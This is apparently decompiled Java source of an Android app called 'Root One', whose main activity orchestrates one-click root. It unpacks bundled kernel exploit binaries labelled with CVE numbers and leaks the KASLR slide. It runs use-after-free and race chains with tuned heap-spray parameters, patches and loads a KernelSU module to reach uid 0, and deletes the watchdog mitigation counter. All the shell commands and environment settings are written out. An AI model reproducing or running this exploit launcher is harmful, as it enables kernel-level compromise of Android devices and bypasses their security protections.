    public void appendLog(final String str) {
        this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.15

            @Override // java.lang.Runnable
            public void run() {
                if (MainActivity.this.logView.getText().toString().equals("等待 Shizuku 就绪…")) {
                    MainActivity.this.logView.setText("");
                }
                MainActivity.this.logView.append(str + "\n");
                StringBuilder sb = MainActivity.this.logBuf;
                sb.append(str);
                sb.append("\n");
                MainActivity.this.scroll.post(new Runnable() { // from class: com.rootone.app.MainActivity.15.1
                    @Override // java.lang.Runnable
                    public void run() {
                        MainActivity.this.scroll.fullScroll(130);
                    }
                });
            }
        });
    }

    private void updateShz(final boolean z, final boolean z2) {
        this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.16

            @Override // java.lang.Runnable
            public void run() {
                boolean z3 = z;
                if (z3 && z2) {
                    MainActivity.this.shzValue.setText("已连接");
                    MainActivity.this.shzValue.setTextColor(MainActivity.C_OK);
                    MainActivity mainActivity = MainActivity.this;
                    mainActivity.setBadge(mainActivity.shzBadge, MainActivity.C_OK);
                    return;
                }
                MainActivity mainActivity2 = MainActivity.this;
                if (z3) {
                    mainActivity2.shzValue.setText("未授权");
                    MainActivity.this.shzValue.setTextColor(MainActivity.C_WARN);
                    MainActivity mainActivity3 = MainActivity.this;
                    mainActivity3.setBadge(mainActivity3.shzBadge, MainActivity.C_WARN);
                    return;
                }
                mainActivity2.shzValue.setText("未连接");
                MainActivity.this.shzValue.setTextColor(MainActivity.C_MUTED);
                MainActivity mainActivity4 = MainActivity.this;
                mainActivity4.setBadge(mainActivity4.shzBadge, MainActivity.C_CARD_SOFT);
            }
        });
    }

    public void refreshStatus() {
        boolean zPingBinder;
        boolean z = false;
        try {
            zPingBinder = Shizuku.pingBinder();
        } catch (Throwable unused) {
            zPingBinder = false;
        }
        if (zPingBinder) {
            try {
                if (Shizuku.checkSelfPermission() == 0) {
                    z = true;
                }
            } catch (Throwable unused2) {
            }
        }
        updateShz(zPingBinder, z);
        if (this.busy) {
            return;
        }
        if ("143204".equals(this.channel)) {
            setStatus("143204 · app 域通道", "无需 Shizuku / ADB · 点击下方开始", C_ACCENT);
            return;
        }
        try {
            if (!zPingBinder) {
                setStatus("Shizuku 未连接", "请先启动 Stellar / Shizuku", C_WARN);
            } else if (!z) {
                setStatus("等待授权", "点击按钮请求 Shizuku 权限", C_WARN);
            } else {
                setStatus("Shizuku 已连接", "点击下方按钮开始", C_ACCENT);
            }
        } catch (Throwable th) {
            setStatus("状态异常", String.valueOf(th), C_ERR);
        }
    }

    public void onButton() {
        if (this.busy) {
            return;
        }
        if ("143204".equals(this.channel)) {
            startWork();
            return;
        }
        try {
            if (!Shizuku.pingBinder()) {
                appendLog("Shizuku 未连接");
                setStatus("Shizuku 未连接", "请先启动 Stellar / Shizuku", C_WARN);
            } else if (Shizuku.checkSelfPermission() != 0) {
                appendLog("请求 Shizuku 权限…");
                Shizuku.requestPermission(REQ_PERM);
            } else {
                startWork();
            }
        } catch (Throwable th) {
            appendLog("错误: " + th);
            setStatus("发生错误", String.valueOf(th), C_ERR);
        }
    }

    public void startWork() {
        if (this.busy) {
            return;
        }
        this.busy = true;
        this.runBtn.setAlpha(0.55f);
        this.runBtn.setClickable(false);
        this.runBtn.setText("正在执行…");
        this.logView.setText("");
        this.logBuf.setLength(0);
        appendLog("— Root One —");
        new Thread(new Runnable() { // from class: com.rootone.app.MainActivity.17
            @Override // java.lang.Runnable
            public void run() {
                Handler handler;
                Runnable runnable;
                try {
                    MainActivity.this.runWork();
                    MainActivity.this.busy = false;
                    handler = MainActivity.this.ui;
                    runnable = new Runnable() { // from class: com.rootone.app.MainActivity.17.1
                        @Override // java.lang.Runnable
                        public void run() {
                            String strSaveLog = MainActivity.this.saveLog();
                            if (strSaveLog != null) {
                                MainActivity.this.logView.append("日志已保存: " + strSaveLog + "\n");
                                StringBuilder sb = MainActivity.this.logBuf;
                                sb.append("日志已保存: ");
                                sb.append(strSaveLog);
                                sb.append("\n");
                            }
                            MainActivity.this.runBtn.setAlpha(1.0f);
                            MainActivity.this.runBtn.setClickable(true);
                            MainActivity.this.runBtn.setText("一键获取 Root");
                        }
                    };
                } catch (Throwable th) {
                    try {
                        MainActivity.this.appendLog("异常: " + th);
                        MainActivity.this.setStatus("发生异常", String.valueOf(th), MainActivity.C_ERR);
                        MainActivity.this.busy = false;
                        handler = MainActivity.this.ui;
                        runnable = new Runnable() { // from class: com.rootone.app.MainActivity.17.2
                            @Override // java.lang.Runnable
                            public void run() {
                                String strSaveLog = MainActivity.this.saveLog();
                                if (strSaveLog != null) {
                                    MainActivity.this.logView.append("日志已保存: " + strSaveLog + "\n");
                                    StringBuilder sb = MainActivity.this.logBuf;
                                    sb.append("日志已保存: ");
                                    sb.append(strSaveLog);
                                    sb.append("\n");
                                }
                                MainActivity.this.runBtn.setAlpha(1.0f);
                                MainActivity.this.runBtn.setClickable(true);
                                MainActivity.this.runBtn.setText("一键获取 Root");
                            }
                        };
                    } catch (Throwable th2) {
                        MainActivity.this.busy = false;
                        MainActivity.this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.17.3
                            @Override // java.lang.Runnable
                            public void run() {
                                String strSaveLog = MainActivity.this.saveLog();
                                if (strSaveLog != null) {
                                    MainActivity.this.logView.append("日志已保存: " + strSaveLog + "\n");
                                    StringBuilder sb = MainActivity.this.logBuf;
                                    sb.append("日志已保存: ");
                                    sb.append(strSaveLog);
                                    sb.append("\n");
                                }
                                MainActivity.this.runBtn.setAlpha(1.0f);
                                MainActivity.this.runBtn.setClickable(true);
                                MainActivity.this.runBtn.setText("一键获取 Root");
                            }
                        });
                        throw th2;
                    }
                }
                handler.post(runnable);
            }
        }, "rootone-work").start();
    }

    private String sh(String str) throws Exception {
        IBinder binder = Shizuku.getBinder();
        if (binder == null) {
            throw new IllegalStateException("Shizuku binder 为空");
        }
        IRemoteProcess iRemoteProcessNewProcess = IShizukuService.Stub.asInterface(binder).newProcess(new String[]{"/system/bin/sh", "-c", str}, null, null);
        FileInputStream fileInputStream = new FileInputStream(iRemoteProcessNewProcess.getInputStream().getFileDescriptor());
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        byte[] bArr = new byte[4096];
        int i = 0;
        while (true) {
            int i2 = fileInputStream.read(bArr);
            if (i2 <= 0) {
                return byteArrayOutputStream.toString("UTF-8").replace("\r", "") + "\n[exit " + iRemoteProcessNewProcess.waitFor() + "]";
            }
            if (i < 524288) {
                byteArrayOutputStream.write(bArr, 0, i2);
                i += i2;
            }
        }
    }

    private static String tail(String str, int i) {
        if (str == null) {
            return "";
        }
        String strTrim = str.trim();
        if (strTrim.length() <= i) {
            return strTrim;
        }
        return "…" + strTrim.substring(strTrim.length() - i);
    }

    private void fail(String str, String str2) {
        String str3 = "";
        if (str2 == null) {
            str2 = "";
        }
        StringBuilder sb = new StringBuilder("失败: ");
        sb.append(str);
        if (str2.length() > 0) {
            str3 = " · " + str2;
        }
        sb.append(str3);
        appendLog(sb.toString());
        setStatus(str, str2, C_ERR);
    }

    private void done(String str, String str2, int i) {
        setStatus(str, str2, i);
        appendLog("✓ " + str);
    }

    public void runWork() throws Exception {
        if ("143204".equals(this.channel)) {
            runWork143204();
            return;
        }
        setStatus("检查 Root 状态", "确认当前是否已有 root…", C_ACCENT);
        appendLog("Root 管理器: " + flavorName());
        String strSh = sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c id 2>&1");
        appendLog("$ su -c id");
        appendLog(tail(strSh, 400));
        if (strSh.contains("uid=0")) {
            done("Root 已生效", "KernelSU 正在此次开机中运行", C_OK);
            return;
        }
        if ("97935".equals(this.channel)) {
            runWork97935();
            return;
        }
        if ("99491".equals(this.channel)) {
            runWork99491();
            return;
        }
        setStatus("准备组件", "释放引擎到 /data/local/tmp …", C_ACCENT);
        appendLog(tail(sh("D=/data/local/tmp/rootone; rm -rf $D; mkdir -p $D; unzip -o -q -d $D \"" + getPackageCodePath() + "\" 'assets/*'; chmod 755 $D/assets/cve99490-cred $D/assets/ko_patch; ls -l $D/assets"), 700));
        setStatus("探测 KASLR slide", "wprobe 泄漏内核基址（约数秒）…", C_ACCENT);
        String strSh2 = sh("cd /data/local/tmp/rootone; CVE99490_PROFILE=$PWD/assets/exp99490.profile timeout 90 ./assets/cve99490-cred wprobe 256 1500 2>&1");
        Matcher matcher = Pattern.compile("slide=(0x[0-9a-fA-F]+)").matcher(strSh2);
        if (!matcher.find()) {
            fail("wprobe 失败", "未取得 slide，可重试");
            appendLog(tail(strSh2, 700));
            return;
        }
        String strGroup = matcher.group(1);
        appendLog("slide = " + strGroup);
        setStatus("修补管理器模块", "按当前 slide 修补 KernelSU LKO…", C_ACCENT);
        String strSh3 = sh("cd /data/local/tmp/rootone; timeout 60 ./assets/ko_patch ./assets/" + FLAVOR_FILES[flavorIndex()] + " ./manager.ko ./assets/hb99490-syms.txt " + strGroup + " \"$(uname -r)\" 2>&1");
        appendLog(tail(strSh3, 400));
        if (!strSh3.contains("PATCHED")) {
            fail("ko_patch 失败", "模块修补未成功");
            return;
        }
        setStatus("加载 KernelSU", "credload 执行中（约 10 秒，请勿操作）…", C_ACCENT);
        String strSh4 = sh("cd /data/local/tmp/rootone; WACOM_99490_RACE=1 WORKTOUCH_RACE=1 P3_CREDLEAK=1 P3_WOFF=0x38 P3_WDATA=ffffffffffffffffffffffffffffffff P3_WSIZE=32 P3_WRSIZE=0 CREDLOAD_KO=$PWD/manager.ko CVE99490_PROFILE=$PWD/assets/exp99490.profile timeout 150 ./assets/cve99490-cred credload 2>&1");
        appendLog(tail(strSh4, 1200));
        if (!strSh4.contains("ksu_live=true") && !strSh4.contains("LOADED")) {
            fail("credload 未成功", "可重试；若设备重启，重新打开应用再点一次");
            return;
        }
        setStatus("校验 Root", "检查 su 与 SELinux 状态…", C_ACCENT);
        String strSh5 = sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'id; getenforce' 2>&1");
        appendLog(tail(strSh5, 400));
        if (!strSh5.contains("uid=0")) {
            fail("su 校验失败", "请重试");
            return;
        }
        setStatus("加载模块脚本", "触发 post-fs-data / services / boot-completed…", C_ACCENT);
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud post-fs-data' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud services' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud boot-completed' </dev/null >/dev/null 2>&1");
        this.rootAt = SystemClock.elapsedRealtime();
        SharedPreferences sharedPreferences = this.prefs;
        if (sharedPreferences != null) {
            sharedPreferences.edit().putLong("root_at", this.rootAt).commit();
        }
        appendLog("✓ 模块脚本已触发（post-fs-data → services → boot-completed）");
        setStatus("自动修复", "清除 RescueParty 看门狗持久计数…", C_ACCENT);
        appendLog(tail(sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'D=/metadata/watchdog/mitigation_count.txt; if [ -f $D ]; then cp -f $D /data/local/tmp/mitigation_count.txt.bak 2>/dev/null; rm -f $D; fi; if [ -f $D ]; then echo 删除失败; else echo 已清除看门狗计数 mitigation_count.txt; fi' 2>&1"), 200));
        appendLog("✓ 自动修复完成：mitigation_count.txt 已清除（备份 /data/local/tmp/mitigation_count.txt.bak）");
        done("Root 已生效", "已自动清除看门狗计数", C_OK);
    }

    public void runWork97935() throws Exception {
        setStatus("准备 97935 组件", "释放引擎到 /data/local/tmp …", C_ACCENT);
        appendLog(tail(sh("D=/data/local/tmp/rootone; rm -rf $D; mkdir -p $D; unzip -o -q -d $D \"" + getPackageCodePath() + "\" 'assets/*'; cd $D/assets; chmod 755 cve97935 cve97935-kopatch hb-patchko cve53361-ko_patch run97935.sh 2>/dev/null; ls -l cve97935 run97935.sh"), 700));
        setStatus("运行 97935 链路", "tracefs hist UAF → KSU（约数秒，请勿操作）…", C_ACCENT);
        String strSh = sh("cd /data/local/tmp/rootone/assets; CVE99491_FLAVOR=" + this.flavor + " CVE99491_MANAGER=" + FLAVOR_PKGS[flavorIndex()] + " CVE99491_SUSFS=0 timeout 240 sh ./run97935.sh 2>&1");
        appendLog(tail(strSh, 1800));
        if (!strSh.contains("DONE") && !strSh.contains("HB_MANAGER=ok")) {
            fail("97935 链路未成功", "请查看日志；若已写内核需整机重启后再试");
            return;
        }
        setStatus("校验 Root", "检查 su 与 SELinux 状态…", C_ACCENT);
        String strSh2 = sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'id; getenforce' 2>&1");
        appendLog(tail(strSh2, 400));
        if (!strSh2.contains("uid=0")) {
            fail("su 校验失败", "请重试");
            return;
        }
        setStatus("加载模块脚本", "触发 post-fs-data / services / boot-completed…", C_ACCENT);
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud post-fs-data' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud services' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud boot-completed' </dev/null >/dev/null 2>&1");
        this.rootAt = SystemClock.elapsedRealtime();
        SharedPreferences sharedPreferences = this.prefs;
        if (sharedPreferences != null) {
            sharedPreferences.edit().putLong("root_at", this.rootAt).commit();
        }
        appendLog("✓ 模块脚本已触发（post-fs-data → services → boot-completed）");
        setStatus("自动修复", "清除 RescueParty 看门狗持久计数…", C_ACCENT);
        appendLog(tail(sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'D=/metadata/watchdog/mitigation_count.txt; if [ -f $D ]; then cp -f $D /data/local/tmp/mitigation_count.txt.bak 2>/dev/null; rm -f $D; fi; if [ -f $D ]; then echo 删除失败; else echo 已清除看门狗计数 mitigation_count.txt; fi' 2>&1"), 200));
        appendLog("✓ 自动修复完成：mitigation_count.txt 已清除（备份 /data/local/tmp/mitigation_count.txt.bak）");
        done("Root 已生效", "97935 通道 · 已自动清除看门狗计数", C_OK);
    }

    private void copyAssetTo(File file, String str, String str2, boolean z) throws Exception {
        File file2 = new File(file, str2);
        if (file2.exists()) {
            file2.setWritable(true, false);
            file2.delete();
        }
        InputStream inputStreamOpen = getAssets().open(str);
        FileOutputStream fileOutputStream = new FileOutputStream(file2);
        try {
            byte[] bArr = new byte[65536];
            while (true) {
                int i = inputStreamOpen.read(bArr);
                if (i <= 0) {
                    break;
                } else {
                    fileOutputStream.write(bArr, 0, i);
                }
            }
            fileOutputStream.flush();
            try {
                fileOutputStream.close();
            } catch (Throwable unused) {
            }
            try {
                inputStreamOpen.close();
            } catch (Throwable unused2) {
            }
            file2.setReadable(true, false);
            file2.setWritable(false, false);
            file2.setExecutable(z, false);
        } catch (Throwable th) {
            try {
                fileOutputStream.close();
            } catch (Throwable unused3) {
            }
            try {
                inputStreamOpen.close();
                throw th;
            } catch (Throwable unused4) {
                throw th;
            }
        }
    }

    private String readTextFile(File file, int i) {
        if (file != null && file.exists()) {
            FileInputStream fileInputStream = null;
            try {
                FileInputStream fileInputStream2 = new FileInputStream(file);
                try {
                    byte[] bArr = new byte[Math.min(i, 65536)];
                    int i2 = fileInputStream2.read(bArr);
                    if (i2 > 0) {
                        String str = new String(bArr, 0, i2, "UTF-8");
                        int iIndexOf = str.indexOf(0);
                        if (iIndexOf >= 0) {
                            str = str.substring(0, iIndexOf);
                        }
                        try {
                            fileInputStream2.close();
                        } catch (Throwable unused) {
                        }
                        return str;
                    }
                    try {
                        fileInputStream2.close();
                    } catch (Throwable unused2) {
                    }
                    return "";
                } catch (Throwable unused3) {
                    fileInputStream = fileInputStream2;
                    if (fileInputStream != null) {
                        try {
                            fileInputStream.close();
                        } catch (Throwable unused4) {
                        }
                    }
                    return "";
                }
            } catch (Throwable unused5) {
            }
        }
        return "";
    }

    private String readTailFile(File file, int i) {
        if (file != null && file.exists()) {
            RandomAccessFile randomAccessFile = null;
            try {
                RandomAccessFile randomAccessFile2 = new RandomAccessFile(file, "r");
                try {
                    long length = randomAccessFile2.length();
                    long jMax = Math.max(0L, length - ((long) i));
                    randomAccessFile2.seek(jMax);
                    int i2 = (int) (length - jMax);
                    byte[] bArr = new byte[i2];
                    int i3 = 0;
                    while (i3 < i2) {
                        int i4 = randomAccessFile2.read(bArr, i3, i2 - i3);
                        if (i4 <= 0) {
                            break;
                        }
                        i3 += i4;
                    }
                    String str = new String(bArr, 0, i3, "UTF-8");
                    try {
                        randomAccessFile2.close();
                    } catch (Throwable unused) {
                    }
                    return str;
                } catch (Throwable unused2) {
                    randomAccessFile = randomAccessFile2;
                    if (randomAccessFile != null) {
                        try {
                            randomAccessFile.close();
                        } catch (Throwable unused3) {
                        }
                    }
                    return "";
                }
            } catch (Throwable unused4) {
            }
        }
        return "";
    }

    /* JADX INFO: Access modifiers changed from: private */
    public boolean is143204KeyLine(String str) {
        if (str == null) {
            return false;
        }
        return str.contains("PROFILE") || str.contains("STAGEA_SUCCESS") || str.contains("HYBRID_LAUNCH") || str.contains("STAGEB_TRIGGERED") || str.contains("STAGEC_TRIGGERED") || str.contains("PARK") || str.contains("HELPER") || str.contains("KSU") || str.contains("ENFORCE") || str.contains("SECCOMP") || str.contains("CRED") || str.contains("FAIL") || str.contains("ERROR");
    }

    private String managerPackageFor143204() {
        int iFlavorIndex = flavorIndex();
        if (iFlavorIndex == 4) {
            try {
                List<ResolveInfo> listQueryIntentActivities = getPackageManager().queryIntentActivities(new Intent("android.intent.action.MAIN").addCategory("android.intent.category.LAUNCHER"), 0);
                if (listQueryIntentActivities != null) {
                    for (ResolveInfo resolveInfo : listQueryIntentActivities) {
                        if (resolveInfo != null && resolveInfo.activityInfo != null && resolveInfo.activityInfo.packageName != null) {
                            String str = resolveInfo.activityInfo.packageName;
                            String lowerCase = str.toLowerCase(Locale.US);
                            if (lowerCase.contains("bakasu") || lowerCase.contains("resuki")) {
                                return str;
                            }
                        }
                    }
                    return "";
                }
                return "";
            } catch (Throwable unused) {
                return "";
            }
        }
        return FLAVOR_PKGS[iFlavorIndex];
    }

    public void runWork143204() throws Exception {
        String str;
        int iExitValue;
        boolean z;
        File file = new File(getFilesDir(), "uar143204");
        if (!file.exists()) {
            file.mkdirs();
        }
        String str2 = getApplicationInfo().nativeLibraryDir;
        File file2 = new File(str2, "libuar_hybrid.so");
        File file3 = new File(str2, "libuar_helper.so");
        File file4 = new File(file, "profile.json");
        File file5 = new File(file, "marker.txt");
        File file6 = new File(file, "hybrid.log");
        File file7 = new File(file, "armed_boot");
        String strTrim = readTextFile(new File("/proc/sys/kernel/random/boot_id"), 128).trim();
        if (strTrim.length() > 0 && file7.exists() && strTrim.equals(readTextFile(file7, 128).trim())) {
            fail("本 boot 已执行过 143204 链", "请整机重启后再试");
            return;
        }
        String strManagerPackageFor143204 = managerPackageFor143204();
        if (strManagerPackageFor143204 == null || strManagerPackageFor143204.length() == 0) {
            fail("未找到可选管理器", "请选择已安装的 Root 管理器");
            return;
        }
        appendLog("Root 管理器: " + flavorName() + " (" + strManagerPackageFor143204 + ")");
        setStatus("准备 143204 组件", "校验原生组件与 profile…", C_ACCENT);
        boolean z2 = false;
        copyAssetTo(file, "uar143204-profile.json", "profile.json", false);
        if (!file2.exists() || !file3.exists()) {
            fail("原生组件缺失", "nativeLibraryDir=" + str2);
            return;
        }
        appendLog("engine: " + file2.getAbsolutePath());
        if (file5.exists()) {
            file5.delete();
        }
        if (file6.exists()) {
            file6.delete();
        }
        if (strTrim.length() > 0) {
            FileOutputStream fileOutputStream = new FileOutputStream(file7);
            fileOutputStream.write(strTrim.getBytes("UTF-8"));
            fileOutputStream.close();
        }
        ProcessBuilder processBuilder = new ProcessBuilder(file2.getAbsolutePath(), "--profile", file4.getAbsolutePath(), "--hybrid");
        processBuilder.directory(file);
        processBuilder.redirectErrorStream(true);
        Map<String, String> mapEnvironment = processBuilder.environment();
        mapEnvironment.put("HYBRID_HELPER", file3.getAbsolutePath());
        mapEnvironment.put("HYBRID_MARKER", file5.getAbsolutePath());
        mapEnvironment.put("HYBRID_LOG", file6.getAbsolutePath());
        mapEnvironment.put("KSU_PACKAGE", strManagerPackageFor143204);
        mapEnvironment.put("CVE143204_PROFILE", file4.getAbsolutePath());
        mapEnvironment.put("PATH", "/system/bin:/system/xbin:/vendor/bin:/sbin:/data/adb/ksu/bin");
        String[][] strArr = {new String[]{"LEAK_ATTEMPTS", "32"}, new String[]{"GATE_ATTEMPTS", "32"}, new String[]{"DELAY_US", "28"}, new String[]{"STORM_TIMERS", "12000"}, new String[]{"STORM_LEAD_US", "25000"}, new String[]{"STORM_SEND_BEFORE_US", "35"}, new String[]{"NO_ROT", "1"}, new String[]{"PORT_SHIFT", "0"}, new String[]{"STAGE_BANDS", "1"}, new String[]{"OLD_CPU", "4"}, new String[]{"MORPH_CPU", "3"}, new String[]{"V_CPU", "5"}, new String[]{"Q_CPU", "2"}, new String[]{"COOL_MS", "0"}, new String[]{"FLUSH_GUARDS", "4096"}, new String[]{"LEAK_DRAIN_2K", "18432"}, new String[]{"UAR_EXIT_ON_LEAK", "1"}, new String[]{"UAR_FSYNC_BEFORE_SCAN", "1"}, new String[]{"FLUSH_DIAG", "1"}, new String[]{"TIME_DIAG", "1"}, new String[]{"DECOY", "1"}, new String[]{"FILTER_PAY", "610"}};
        for (int i = 0; i < 22; i++) {
            String[] strArr2 = strArr[i];
            mapEnvironment.put(strArr2[0], strArr2[1]);
        }
        setStatus("运行 143204 链路", "app 域无特权提权中（约 5–10 秒，请保持前台）…", C_ACCENT);
        appendLog("启动 143204 app 域链路（无需 Shizuku / ADB）…");
        final Process processStart = processBuilder.start();
        this.proc143204 = processStart;
        Thread thread = new Thread(new Runnable() { // from class: com.rootone.app.MainActivity.18

            @Override // java.lang.Runnable
            public void run() {
                BufferedReader bufferedReader = null;
                try {
                    try {
                        BufferedReader bufferedReader2 = new BufferedReader(new InputStreamReader(processStart.getInputStream(), "UTF-8"));
                        int i2 = 0;
                        while (true) {
                            try {
                                String line = bufferedReader2.readLine();
                                if (line != null) {
                                    if (i2 < 20 || (i2 < 120 && MainActivity.this.is143204KeyLine(line))) {
                                        MainActivity.this.appendLog("[uar] " + line);
                                        i2++;
                                    }
                                } else {
                                    bufferedReader2.close();
                                    return;
                                }
                            } catch (Throwable unused) {
                                bufferedReader = bufferedReader2;
                                if (bufferedReader != null) {
                                    bufferedReader.close();
                                    return;
                                }
                                return;
                            }
                        }
                    } catch (Throwable unused2) {
                    }
                } catch (Throwable unused3) {
                }
            }
        }, "rootone-143204-log");
        thread.setDaemon(true);
        thread.start();
        long jElapsedRealtime = SystemClock.elapsedRealtime() + 150000;
        String textFile = "";
        while (true) {
            str = null;
            if (SystemClock.elapsedRealtime() >= jElapsedRealtime) {
                break;
            }
            Thread.sleep(200L);
            textFile = readTextFile(file5, 32768);
            if (!textFile.contains("RESULT=KSU_LIVE") || !textFile.contains("KSU_HELPER_DONE")) {
                if (textFile.contains("RESULT=KSU_NOT_LIVE") || textFile.contains("RESULT=KSUD_MISSING") || textFile.contains("KSU_PACKAGE_INVALID") || textFile.contains("KSUD_FIND_FAIL")) {
                    str = "helper 报告失败";
                    break;
                }
                String tailFile = readTailFile(file6, 4096);
                if (tailFile.contains("PARK reason=")) {
                    str = "uar 已 park: " + tail(tailFile, 200);
                    break;
                }
                try {
                    iExitValue = processStart.exitValue();
                    z = true;
                } catch (IllegalThreadStateException unused) {
                    iExitValue = C_TXT;
                    z = false;
                }
                if (z && !textFile.contains("RESULT=KSU_LIVE")) {
                    str = "uar 提前退出 rc=" + iExitValue;
                    break;
                }
            } else {
                z2 = true;
                break;
            }
        }
        String tailFile2 = readTailFile(file6, 2500);
        if (tailFile2.length() > 0) {
            appendLog(tail(tailFile2, 1600));
        }
        if (textFile.length() > 0) {
            appendLog(tail(textFile, 1600));
        }
        if (!z2) {
            if (str == null) {
                str = "超时（进程保持驻留，请勿强杀；建议重启）";
            }
            fail("143204 链路未成功", str);
        } else {
            done("Root 已生效", "143204 app 域通道 · " + flavorName() + " · 仅本次开机有效", C_OK);
            appendLog("提示: 143204 依赖驻留 keeper 进程，请勿强杀本应用；重启即恢复。");
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void runWork99491() throws Exception {
        setStatus("准备 99491 组件", "释放 Wacom UAF 引擎到 /data/local/tmp …", C_ACCENT);
        appendLog(tail(sh("D=/data/local/tmp/rootone; rm -rf $D; mkdir -p $D; unzip -o -q -d $D \"" + getPackageCodePath() + "\" 'assets/*'; cp -f $D/assets/cve99491 /data/local/tmp/cve99491; cp -f $D/assets/ksud99491-patched /data/local/tmp/ksud_patched; cp -f $D/assets/ks-99491-6.6.ko /data/local/tmp/ks-6.6.ko; cp -f $D/assets/run99491.sh /data/local/tmp/root99491.sh; chmod 755 /data/local/tmp/cve99491 /data/local/tmp/ksud_patched /data/local/tmp/root99491.sh; ls -l /data/local/tmp/cve99491 /data/local/tmp/ksud_patched /data/local/tmp/ks-6.6.ko"), 800));
        setStatus("运行 99491 链路", "Wacom HID touch_input UAF（约 10–40 秒，请勿操作）…", C_ACCENT);
        String out = sh("cd /data/local/tmp; timeout 240 sh ./root99491.sh 2>&1");
        appendLog(tail(out, 1800));
        if (!out.contains("DONE") && !out.contains("HB_MANAGER=ok")) {
            fail("99491 链路未成功", "查看日志；若已写内核请整机重启后再试");
            return;
        }
        setStatus("校验 Root", "检查 su 与 SELinux 状态…", C_ACCENT);
        String chk = sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'id; getenforce' 2>&1");
        appendLog(tail(chk, 400));
        if (!chk.contains("uid=0")) {
            fail("su 校验失败", "请重试");
            return;
        }
        setStatus("加载模块脚本", "触发 post-fs-data / services / boot-completed…", C_ACCENT);
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud post-fs-data' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud services' </dev/null >/dev/null 2>&1");
        sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH timeout 40 su -c '/data/adb/ksud boot-completed' </dev/null >/dev/null 2>&1");
        this.rootAt = SystemClock.elapsedRealtime();
        if (this.prefs != null) {
            this.prefs.edit().putLong("root_at", this.rootAt).commit();
        }
        appendLog("✓ 模块脚本已触发（post-fs-data → services → boot-completed）");
        setStatus("自动修复", "清除 RescueParty 看门狗持久计数…", C_ACCENT);
        appendLog(tail(sh("PATH=/data/adb/ksu/bin:/data/adb/fina/bin:$PATH su -c 'D=/metadata/watchdog/mitigation_count.txt; if [ -f $D ]; then cp -f $D /data/local/tmp/mitigation_count.txt.bak 2>/dev/null; rm -f $D; fi; if [ -f $D ]; then echo 删除失败; else echo 已清除看门狗计数 mitigation_count.txt; fi' 2>&1"), 200));
        appendLog("✓ 自动修复完成：mitigation_count.txt 已清除（备份 /data/local/tmp/mitigation_count.txt.bak）");
        done("Root 已生效", "99491 备用通道 · 已自动清除看门狗计数", C_OK);
    }
}
